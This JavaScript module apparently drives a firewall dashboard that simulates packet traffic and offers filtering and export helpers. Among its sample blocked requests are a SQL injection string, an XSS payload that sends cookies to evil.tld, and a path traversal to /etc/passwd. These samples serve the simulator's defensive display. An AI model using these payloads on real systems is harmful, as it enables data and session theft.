let packetSeq = 10420;

const HOST_IPS = ['192.168.1.14', '10.0.0.12', '127.0.0.1'];
const EXTERNAL_SOURCES = [
  '192.168.1.42',
  '192.168.1.105',
  '10.0.0.88',
  '172.16.4.21',
  '45.155.205.233',
  '185.220.101.47',
  '103.82.19.114',
  '34.117.59.81',
  '52.94.236.248',
  '91.240.118.172',
];

const USER_AGENTS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0',
  'curl/8.7.1',
  'PostmanRuntime/7.42.0',
  'sqlmap/1.8.4#stable',
  'Nikto/2.5.0',
  'Mozilla/5.0 (X11; Linux x86_64) Firefox/132.0',
  'python-requests/2.32.3',
];

const TEMPLATES = [
  {
    protocol: 'HTTPS',
    destinationPort: 443,
    method: 'GET',
    path: '/api/v1/sessions/status',
    actionTaken: 'ALLOWED',
    flags: ['ACK', 'PSH'],
    threatScore: 4,
    threatCategory: '',
    ruleName: 'DEFAULT-HTTPS-ALLOW',
    reason: 'Valid TLS 1.3 session & clean HTTP/2 headers',
    headers: {
      host: 'app.bastionx.local',
      'user-agent': USER_AGENTS[0],
      accept: 'application/json',
      'x-forwarded-for': '192.168.1.42',
      'sec-fetch-mode': 'cors',
    },
    payloadPreview: 'GET /api/v1/sessions/status HTTP/2.0 | TLS_AES_256_GCM_SHA384',
  },
  {
    protocol: 'HTTP',
    destinationPort: 5000,
    method: 'POST',
    path: '/api/auth/login',
    actionTaken: 'ALLOWED',
    flags: ['ACK', 'PSH'],
    threatScore: 12,
    threatCategory: '',
    ruleName: 'API-GATEWAY-ALLOW',
    reason: 'Passed schema & credential stuffing checks',
    headers: {
      host: 'localhost:5000',
      'content-type': 'application/json',
      'user-agent': USER_AGENTS[5],
      origin: 'http://localhost:5173',
      'x-request-id': 'req_89fa21c4',
    },
    payloadPreview: '{"username":"secops_admin","mfa":"totp_verified"}',
  },
  {
    protocol: 'HTTP',
    destinationPort: 80,
    method: 'GET',
    path: "/products?id=1' UNION SELECT username,password FROM users--",
    actionTaken: 'BLOCKED',
    flags: ['ACK', 'PSH'],
    threatScore: 96,
    threatCategory: 'SQL Injection',
    ruleName: 'CRS-942100-SQLI',
    reason: 'Detected UNION SELECT SQL injection signature in query string',
    headers: {
      host: 'store.bastionx.local',
      'user-agent': USER_AGENTS[3],
      accept: '*/*',
      'x-forwarded-for': '185.220.101.47',
      connection: 'keep-alive',
    },
    payloadPreview: "GET /products?id=1' UNION SELECT username,password FROM users-- HTTP/1.1",
  },
  {
    protocol: 'HTTPS',
    destinationPort: 443,
    method: 'POST',
    path: '/api/comments',
    actionTaken: 'BLOCKED',
    flags: ['ACK', 'PSH'],
    threatScore: 89,
    threatCategory: 'XSS Attempt',
    ruleName: 'CRS-941110-XSS',
    reason: 'Inline script payload detected in JSON body',
    headers: {
      host: 'portal.bastionx.local',
      'content-type': 'application/json',
      'user-agent': USER_AGENTS[6],
      'x-forwarded-for': '45.155.205.233',
      referer: 'https://portal.bastionx.local/feed',
    },
    payloadPreview: '{"comment":"<script>fetch(\'https://evil.tld/?c=\'+document.cookie)</script>"}',
  },
  {
    protocol: 'TCP',
    destinationPort: 22,
    method: '',
    path: '',
    actionTaken: 'BLOCKED',
    flags: ['SYN'],
    threatScore: 84,
    threatCategory: 'Port Scan',
    ruleName: 'ACL-DENY-EXT-SSH',
    reason: 'Unauthorized inbound SYN probe on administrative port 22',
    headers: {
      'tcp-window': '1024',
      'tcp-mss': '1460',
      'ip-tos': '0x00',
    },
    payloadPreview: 'TCP SYN Seq=0 Win=1024 Len=0 MSS=1460 [Stealth Scan Fingerprint]',
  },
  {
    protocol: 'DNS',
    destinationPort: 53,
    method: 'QUERY',
    path: 'A api.bastionx.local',
    actionTaken: 'ALLOWED',
    flags: ['RD'],
    threatScore: 3,
    threatCategory: '',
    ruleName: 'DNS-RESOLVER-ALLOW',
    reason: 'Standard A-record lookup within rate threshold',
    headers: {
      'dns-opcode': 'QUERY',
      'dns-qtype': 'A',
      'dns-class': 'IN',
    },
    payloadPreview: 'DNS Standard Query 0x4b12 A api.bastionx.local',
  },
  {
    protocol: 'HTTP',
    destinationPort: 8080,
    method: 'GET',
    path: '/../../../../etc/passwd',
    actionTaken: 'BLOCKED',
    flags: ['ACK', 'PSH'],
    threatScore: 93,
    threatCategory: 'Path Traversal',
    ruleName: 'CRS-930100-LFI',
    reason: 'Directory traversal sequence blocked in URI path',
    headers: {
      host: '192.168.1.14:8080',
      'user-agent': USER_AGENTS[4],
      accept: '*/*',
      'x-real-ip': '91.240.118.172',
    },
    payloadPreview: 'GET /../../../../etc/passwd HTTP/1.1',
  },
  {
    protocol: 'HTTPS',
    destinationPort: 443,
    method: 'POST',
    path: '/api/v1/tokens/refresh',
    actionTaken: 'RATE_LIMITED',
    flags: ['ACK', 'PSH'],
    threatScore: 67,
    threatCategory: 'Burst Rate Limit',
    ruleName: 'RL-AUTH-60RPM',
    reason: 'Exceeded 60 req/min sliding window on auth endpoint',
    headers: {
      host: 'auth.bastionx.local',
      'user-agent': USER_AGENTS[1],
      authorization: 'Bearer eyJhbGciOi...redacted',
      'x-forwarded-for': '103.82.19.114',
    },
    payloadPreview: '{"grant_type":"refresh_token","client_id":"web-console"}',
  },
  {
    protocol: 'UDP',
    destinationPort: 443,
    method: 'QUIC',
    path: 'HTTP/3 Initial',
    actionTaken: 'ALLOWED',
    flags: ['QUIC'],
    threatScore: 6,
    threatCategory: '',
    ruleName: 'QUIC-H3-ALLOW',
    reason: 'Valid QUIC v1 transport handshake',
    headers: {
      'quic-version': '0x00000001',
      alpn: 'h3',
      sni: 'cdn.bastionx.local',
    },
    payloadPreview: 'QUIC Initial DCID=7f9a21e4 SCID=11c0a9 Len=1200',
  },
  {
    protocol: 'ICMP',
    destinationPort: 0,
    method: 'ECHO',
    path: 'Type 8 Code 0',
    actionTaken: 'LOGGED',
    flags: ['ECHO-REQ'],
    threatScore: 28,
    threatCategory: 'Host Discovery',
    ruleName: 'ICMP-AUDIT-LOG',
    reason: 'ICMP echo request logged for network visibility',
    headers: {
      'icmp-type': '8 (Echo Request)',
      'icmp-code': '0',
      'icmp-seq': '41',
    },
    payloadPreview: 'ICMP Echo Request id=0x0412 seq=41 ttl=56 bytes=64',
  },
  {
    protocol: 'TCP',
    destinationPort: 27017,
    method: 'WIRE',
    path: 'OP_MSG waf_db',
    actionTaken: 'ALLOWED',
    flags: ['ACK', 'PSH'],
    threatScore: 2,
    threatCategory: '',
    ruleName: 'LOCAL-MONGO-ALLOW',
    reason: 'Authorized loopback traffic to MongoDB waf_db',
    headers: {
      'mongo-db': 'waf_db',
      'mongo-op': 'OP_MSG',
      'tcp-window': '65535',
    },
    payloadPreview: 'MongoDB Wire Protocol OP_MSG db=waf_db collection=trafficlogs',
  },
  {
    protocol: 'TLS',
    destinationPort: 443,
    method: 'HANDSHAKE',
    path: 'ClientHello',
    actionTaken: 'ALLOWED',
    flags: ['ACK', 'PSH'],
    threatScore: 5,
    threatCategory: '',
    ruleName: 'TLS13-STRICT',
    reason: 'Modern cipher suite & valid JA3 fingerprint',
    headers: {
      'tls-version': 'TLSv1.3',
      sni: 'api.bastionx.local',
      'ja3-hash': '771,4865-4866-4867-49195',
    },
    payloadPreview: 'TLSv1.3 Record Layer: Handshake Protocol: Client Hello',
  },
];

function randInt(min, max) {
  return Math.floor(Math.random() * (max - min + 1)) + min;
}

function pick(arr) {
  return arr[Math.floor(Math.random() * arr.length)];
}

export function generateLivePacket(timestampOverride = null) {
  // Weight normal traffic higher than attack traffic (~72% allowed, ~18% blocked, ~10% logged/rate-limited)
  const roll = Math.random();
  let pool;
  if (roll < 0.68) {
    pool = TEMPLATES.filter((t) => t.actionTaken === 'ALLOWED');
  } else if (roll < 0.88) {
    pool = TEMPLATES.filter((t) => t.actionTaken === 'BLOCKED');
  } else {
    pool = TEMPLATES.filter((t) => t.actionTaken === 'LOGGED' || t.actionTaken === 'RATE_LIMITED');
  }

  const tpl = pick(pool);
  packetSeq += 1;

  const isLocalMongo = tpl.destinationPort === 27017;
  const sourceIp = isLocalMongo ? '127.0.0.1' : pick(EXTERNAL_SOURCES);
  const destinationIp = isLocalMongo ? '127.0.0.1' : pick(HOST_IPS);
  const sourcePort = tpl.protocol === 'ICMP' ? 0 : randInt(32768, 65000);
  const now = timestampOverride ? new Date(timestampOverride) : new Date();

  const headers = { ...tpl.headers };
  if (headers['x-request-id']) {
    headers['x-request-id'] = `req_${Math.random().toString(16).slice(2, 10)}`;
  }

  return {
    id: `PKT-${packetSeq}`,
    timestamp: now.toISOString(),
    sourceIp,
    sourcePort,
    destinationIp,
    destinationPort: tpl.destinationPort,
    protocol: tpl.protocol,
    direction: 'INBOUND',
    interfaceName: destinationIp === '127.0.0.1' ? 'lo0' : 'eth0',
    method: tpl.method,
    path: tpl.path,
    flags: tpl.flags,
    headers,
    packetSize: tpl.protocol === 'ICMP' ? 64 : randInt(128, 2480),
    ttl: isLocalMongo ? 128 : pick([52, 56, 64, 118, 128]),
    latencyMs: Number((Math.random() * 1.9 + 0.15).toFixed(2)),
    threatScore: Math.max(0, Math.min(100, tpl.threatScore + randInt(-3, 3))),
    threatCategory: tpl.threatCategory,
    actionTaken: tpl.actionTaken,
    ruleName: tpl.ruleName,
    reason: tpl.reason,
    payloadPreview: tpl.payloadPreview,
    source: 'LIVE_STREAM',
    isNew: true,
  };
}

export function seedInitialPackets(count = 36) {
  const now = Date.now();
  const list = [];
  for (let i = 0; i < count; i += 1) {
    const ts = now - (count - i) * randInt(450, 1400);
    const pkt = generateLivePacket(ts);
    pkt.isNew = false;
    list.unshift(pkt);
  }
  return list;
}

export function normalizeBackendLog(doc) {
  const headersObj =
    doc.headers && typeof doc.headers === 'object' ? { ...doc.headers } : {};

  return {
    id: doc._id || `DB-${Math.random().toString(16).slice(2, 8)}`,
    timestamp: doc.createdAt || new Date().toISOString(),
    sourceIp: doc.sourceIp || '0.0.0.0',
    sourcePort: doc.sourcePort ?? 0,
    destinationIp: doc.destinationIp || '127.0.0.1',
    destinationPort: doc.destinationPort ?? 0,
    protocol: (doc.protocol || 'HTTP').toUpperCase(),
    direction: doc.direction || 'INBOUND',
    interfaceName: doc.interfaceName || 'eth0',
    method: doc.method || '',
    path: doc.path || '',
    flags: Array.isArray(doc.flags) ? doc.flags : [],
    headers: headersObj,
    packetSize: doc.packetSize || (doc.payloadPreview ? doc.payloadPreview.length : 0),
    ttl: doc.ttl || 64,
    latencyMs: doc.latencyMs || 0.5,
    threatScore: doc.threatScore ?? (doc.actionTaken === 'BLOCKED' ? 90 : 5),
    threatCategory: doc.threatCategory || '',
    actionTaken: doc.actionTaken || 'ALLOWED',
    ruleName: doc.matchedRule?.name || doc.ruleName || 'WAF-RULE',
    reason: doc.reason || '-',
    payloadPreview: doc.payloadPreview || '',
    source: 'WAF_DB',
    isNew: false,
  };
}

/**
 * Matches port input supporting exact ("443"), comma-list ("80,443,5000"), or range ("1024-65535").
 */
export function matchesPortExpression(port, expr) {
  if (!expr || !expr.trim()) return true;
  if (port === null || port === undefined) return false;
  const numPort = Number(port);

  const tokens = expr
    .split(',')
    .map((s) => s.trim())
    .filter(Boolean);

  return tokens.some((token) => {
    if (token.includes('-')) {
      const [startStr, endStr] = token.split('-').map((s) => s.trim());
      const start = Number(startStr);
      const end = Number(endStr);
      if (!Number.isNaN(start) && !Number.isNaN(end)) {
        return numPort >= Math.min(start, end) && numPort <= Math.max(start, end);
      }
      return false;
    }
    const exact = Number(token);
    if (!Number.isNaN(exact)) {
      return numPort === exact;
    }
    return String(numPort).includes(token);
  });
}

export const INITIAL_FILTERS = {
  search: '',
  sourceIp: '',
  destinationIp: '',
  sourcePort: '',
  destinationPort: '',
  protocol: 'ALL',
  actionTaken: 'ALL',
  timePreset: 'ALL', // ALL | 1m | 5m | 15m | 1h | CUSTOM
  fromTime: '',
  toTime: '',
  headerKey: '',
  headerValue: '',
};

export function filterPackets(packets, filters) {
  const now = Date.now();
  const presetMsMap = {
    '1m': 60 * 1000,
    '5m': 5 * 60 * 1000,
    '15m': 15 * 60 * 1000,
    '1h': 60 * 60 * 1000,
  };

  const fromMs =
    filters.timePreset === 'CUSTOM' && filters.fromTime
      ? new Date(filters.fromTime).getTime()
      : presetMsMap[filters.timePreset]
        ? now - presetMsMap[filters.timePreset]
        : null;

  const toMs =
    filters.timePreset === 'CUSTOM' && filters.toTime
      ? new Date(filters.toTime).getTime()
      : null;

  const q = filters.search.trim().toLowerCase();
  const srcIp = filters.sourceIp.trim().toLowerCase();
  const dstIp = filters.destinationIp.trim().toLowerCase();
  const hKey = filters.headerKey.trim().toLowerCase();
  const hVal = filters.headerValue.trim().toLowerCase();

  return packets.filter((pkt) => {
    if (filters.protocol !== 'ALL' && pkt.protocol !== filters.protocol) {
      return false;
    }
    if (filters.actionTaken !== 'ALL' && pkt.actionTaken !== filters.actionTaken) {
      return false;
    }
    if (srcIp && !pkt.sourceIp.toLowerCase().includes(srcIp)) {
      return false;
    }
    if (dstIp && !pkt.destinationIp.toLowerCase().includes(dstIp)) {
      return false;
    }
    if (!matchesPortExpression(pkt.sourcePort, filters.sourcePort)) {
      return false;
    }
    if (!matchesPortExpression(pkt.destinationPort, filters.destinationPort)) {
      return false;
    }

    const pktTime = new Date(pkt.timestamp).getTime();
    if (fromMs && pktTime < fromMs) return false;
    if (toMs && pktTime > toMs) return false;

    if (hKey || hVal) {
      const entries = Object.entries(pkt.headers || {});
      const matchedHeader = entries.some(([k, v]) => {
        const keyLower = k.toLowerCase();
        const valLower = String(v).toLowerCase();
        if (hKey && hVal) return keyLower.includes(hKey) && valLower.includes(hVal);
        if (hKey) return keyLower.includes(hKey);
        return valLower.includes(hVal);
      });
      if (!matchedHeader) return false;
    }

    if (q) {
      const headerBlob = Object.entries(pkt.headers || {})
        .map(([k, v]) => `${k}:${v}`)
        .join(' ')
        .toLowerCase();

      const haystack = [
        pkt.id,
        pkt.sourceIp,
        String(pkt.sourcePort),
        pkt.destinationIp,
        String(pkt.destinationPort),
        pkt.protocol,
        pkt.method,
        pkt.path,
        pkt.actionTaken,
        pkt.ruleName,
        pkt.threatCategory,
        pkt.reason,
        pkt.payloadPreview,
        headerBlob,
      ]
        .join(' ')
        .toLowerCase();

      if (!haystack.includes(q)) return false;
    }

    return true;
  });
}

export function formatTimeMs(isoString) {
  const d = new Date(isoString);
  const hh = String(d.getHours()).padStart(2, '0');
  const mm = String(d.getMinutes()).padStart(2, '0');
  const ss = String(d.getSeconds()).padStart(2, '0');
  const ms = String(d.getMilliseconds()).padStart(3, '0');
  return `${hh}:${mm}:${ss}.${ms}`;
}

export function formatBytes(bytes) {
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(2)} MB`;
}

export function toHexDump(text) {
  const str = text || '';
  const bytes = Array.from(new TextEncoder().encode(str));
  const lines = [];

  for (let offset = 0; offset < bytes.length; offset += 16) {
    const chunk = bytes.slice(offset, offset + 16);
    const addr = offset.toString(16).padStart(4, '0');
    const hex = chunk
      .map((b) => b.toString(16).padStart(2, '0'))
      .join(' ')
      .padEnd(47, ' ');
    const ascii = chunk.map((b) => (b >= 32 && b <= 126 ? String.fromCharCode(b) : '.')).join('');
    lines.push(`${addr}  ${hex}  |${ascii}|`);
  }

  return lines.length > 0 ? lines.join('\n') : '0000  (empty payload)';
}

export function exportPacketsAsCSV(packets) {
  const cols = [
    'id',
    'timestamp',
    'actionTaken',
    'protocol',
    'sourceIp',
    'sourcePort',
    'destinationIp',
    'destinationPort',
    'method',
    'path',
    'packetSize',
    'threatScore',
    'ruleName',
    'reason',
    'headers',
  ];

  const escapeCsv = (val) => {
    const str = typeof val === 'object' && val !== null ? JSON.stringify(val) : String(val ?? '');
    return `"${str.replace(/"/g, '""')}"`;
  };

  const rows = [
    cols.join(','),
    ...packets.map((p) => cols.map((c) => escapeCsv(p[c])).join(',')),
  ];

  const blob = new Blob([rows.join('\n')], { type: 'text/csv;charset=utf-8;' });
  const url = URL.createObjectURL(blob);
  const link = document.createElement('a');
  link.href = url;
  link.download = `bastionx-packets-${new Date().toISOString().replace(/[:.]/g, '-')}.csv`;
  link.click();
  URL.revokeObjectURL(url);
}
